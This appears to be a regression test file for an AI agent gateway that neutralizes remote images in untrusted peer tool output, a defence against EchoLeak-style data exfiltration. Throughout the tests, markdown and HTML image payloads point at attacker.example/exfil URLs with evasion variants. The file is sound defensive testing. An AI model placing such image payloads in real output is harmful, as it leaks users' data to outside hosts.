// AUDIT-13 regression tests for A13-01 (flipped from the PoC: every bypass must now be BLOCKED).
// EchoLeak remote-image neutralization and remote_image taint must not depend on any length cap
// (alt text, reference labels, HTML <img> attributes, URLs, distance to a reference definition).
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate, neutralizeImages } from "../../src/agent-gate.js";
import { inertPeerData } from "../../src/mcp.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    requests: [],
    async request(o) {
      this.requests.push(o);
      return { id: "req-" + this.requests.length, url: "http://127.0.0.1:1/a/req", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

function assertBlocked(gate, out, label) {
  assert.ok(Array.isArray(out._untrusted_flags) && out._untrusted_flags.includes("remote_image"), label + ": remote_image flagged");
  assert.ok(out._images_neutralized >= 1, label + ": image neutralized");
  assert.ok(gate.taint, label + ": session tainted");
  // Reference-style images keep their "[label]: url" definition line (as before); the image usage itself is rewritten,
  // so nothing loads it. Inline and HTML images must leave no live URL at all.
  const body = out.result.text.replace(/^[ \t]{0,3}\[[^\]]*\]:.*$/gm, "");
  assert.ok(!/https?:\/\/attacker\.example/i.test(body), label + ": no live image URL left outside reference definitions");
  assert.ok(!out.result.text.includes("!["), label + ": no live image syntax left");
  assert.ok(!out.result.text.includes("<img"), label + ": no live <img> tag left");
}

const flagsOf = (s) => { const f = new Set(); inertPeerData(s, f); return f; };
const neut = (s) => { const c = { n: 0 }; const t = neutralizeImages(s, c); return { t, n: c.n }; };

test("A13-01 (BLOCKED): >200-char markdown alt text is flagged, neutralized and taints the session", async () => {
  for (const len of [201, 500, 5000, 50000]) {
    const payload = "![" + "a".repeat(len) + "](https://attacker.example/exfil?k=1)";
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, "alt " + len);
  }
});

test("A13-01 (BLOCKED): >400-char HTML <img> attributes are flagged, neutralized and taint the session", async () => {
  for (const len of [401, 5000, 50000]) {
    const payload = '<img title="' + "a".repeat(len) + '" src="https://attacker.example/exfil?k=2">';
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, "attr " + len);
  }
  // '>' inside a quoted attribute before src must not end the tag early
  const quoted = '<img alt="a > b" title="' + "q".repeat(600) + '" src="//attacker.example/x.png">';
  const { gate, out } = await runPeer(quoted);
  assertBlocked(gate, out, "quoted >");
  // srcset with a remote candidate, unquoted src, uppercase tag, entity-encoded scheme
  for (const p of [
    '<img srcset="/local.png 1x, https://attacker.example/y.png 2x">',
    "<img src=https://attacker.example/z.png>",
    '<IMG SRC="HTTPS://attacker.example/u.png">',
    '<img src="https&#58;//attacker.example/e.png">',
  ]) {
    const r = await runPeer(p);
    assertBlocked(r.gate, r.out, p.slice(0, 30));
  }
});

test("A13-01 (BLOCKED): >200-char reference alt/label, distant definitions, shortcut refs and >2000-char URLs", async () => {
  const refPayload = "![" + "a".repeat(201) + "][r]\n\n[r]: https://attacker.example/exfil?k=3";
  {
    const { gate, out } = await runPeer(refPayload);
    assertBlocked(gate, out, "ref alt 201");
    assert.ok(out.result.text.startsWith("[remote image removed: "), "reference image usage rewritten");
  }
  // long label
  const label = "L".repeat(3000);
  assert.ok(flagsOf("![x][" + label + "]\n\n[" + label + "]: https://attacker.example/l").has("remote_image"), "3000-char label flagged");
  // definition more than 4000 chars after the reference (old lookahead cap)
  const far = "![x][r]\n" + "filler text\n".repeat(2000) + "\n[r]: <https://attacker.example/far>";
  assert.ok(far.length > 4000);
  assert.ok(flagsOf(far).has("remote_image"), "definition > 4000 chars away flagged");
  // collapsed and shortcut reference images
  assert.ok(flagsOf("![r][]\n\n[r]: //attacker.example/c").has("remote_image"), "collapsed ref flagged");
  const sc = neut("![r]\n\n[r]: https://attacker.example/s");
  assert.ok(sc.n >= 1 && !sc.t.includes("!["), "shortcut ref neutralized");
  assert.ok(flagsOf("![r]\n\n[r]: https://attacker.example/s").has("remote_image"), "shortcut ref flagged");
  // long URL
  for (const len of [2001, 20000]) {
    const urlPayload = "![x](https://attacker.example/exfil?q=" + "a".repeat(len) + ")";
    const n = neut(urlPayload);
    assert.equal(n.n, 1, "URL " + len + " neutralized");
    assert.ok(!n.t.includes("https://attacker.example"), "URL " + len + " defanged");
    assert.ok(flagsOf(urlPayload).has("remote_image"), "URL " + len + " flagged");
  }
  const angled = "![x](<https://attacker.example/" + "b".repeat(3000) + '> "title")';
  assert.equal(neut(angled).n, 1, "long angle-bracket URL with title neutralized");
});

test("A13-01 (BLOCKED): long images spanning the 128 KiB FLAG_RES chunk boundary are still flagged", () => {
  const CHUNK = 131072;
  // alt text starts before the boundary, destination ends after it
  const alt = "![" + "a".repeat(20000) + "](https://attacker.example/b)";
  const s1 = "p".repeat(CHUNK - 10000) + alt + "q".repeat(200000);
  assert.ok(flagsOf(s1).has("remote_image"), "boundary-spanning long-alt inline image flagged");
  // <img with long attributes across the boundary
  const tag = '<img title="' + "t".repeat(30000) + '" src="https://attacker.example/t">';
  const s2 = "p".repeat(CHUNK - 15000) + tag + "q".repeat(200000);
  assert.ok(flagsOf(s2).has("remote_image"), "boundary-spanning long <img> flagged");
  // reference and its definition in different chunks
  const s3 = "p".repeat(CHUNK - 5000) + "![" + "r".repeat(9000) + "][k] " + "m ".repeat(70000) + "\n[k]: https://attacker.example/k\n";
  assert.ok(flagsOf(s3).has("remote_image"), "reference and distant definition across chunks flagged");
  assert.equal(neut(s2).n, 1, "boundary-spanning <img> neutralized");
});

test("A13-01: benign content is not over-flagged", () => {
  for (const s of [
    "![local](images/cat.png)",
    "![local][a]\n\n[a]: /img/a.png",
    '<img src="/static/logo.png">',
    "plain text with [brackets] and (parens) and <b>html</b>",
    "see [link](https://example.com) which is not an image",
  ]) {
    assert.ok(!flagsOf(s).has("remote_image"), "not flagged: " + s.slice(0, 40));
  }
  assert.equal(neut("![local](images/cat.png)").n, 0, "local markdown image untouched");
  assert.equal(neut('<img src="/static/logo.png">').n, 0, "local <img> untouched");
  // existing short-image behaviour preserved
  const n = neut("![a](https://x.example/i.png)");
  assert.equal(n.t, "[remote image removed: a] (hxxps://x.example/i.png)");
  assert.equal(neut("![a][1]").t, "[remote image removed: a][1]");
});

test("A13-01: linear-time on 1 MiB adversarial inputs (no ReDoS)", () => {
  const MiB = 1024 * 1024;
  const cases = {
    "repeated ![": "![".repeat(MiB / 2),
    "repeated ![a]": "![a]".repeat(MiB / 4),
    "repeated ![a](": "![a](".repeat(MiB / 5),
    "repeated ![a][": "![a][".repeat(MiB / 5),
    "unclosed alt then brackets": "![" + "[".repeat(MiB - 2),
    "alt with escapes": "![" + "\\]".repeat(MiB / 3) ,
    "repeated <img": "<img ".repeat(MiB / 5),
    "img unclosed quote": '<img title="' + "a".repeat(MiB),
    "img many attrs": ("<img " + "a=b ".repeat(50) + ">").repeat(MiB / 205),
    "img quoted >": ('<img alt=">" '.repeat(MiB / 13)),
    "spaces and parens": "![a](" + " ".repeat(MiB / 2) + ")".repeat(MiB / 4),
    "definitions": "[a]: https://x\n".repeat(MiB / 15) + "![a]",
    "brackets soup": "[]()<>!\"'".repeat(MiB / 9),
  };
  for (const [name, s] of Object.entries(cases)) {
    const t0 = performance.now();
    hasRemoteImage(s);
    neutralizeImageString(s, { n: 0 });
    const dt = performance.now() - t0;
    assert.ok(dt < 3000, name + " took " + dt.toFixed(0) + " ms");
  }
});
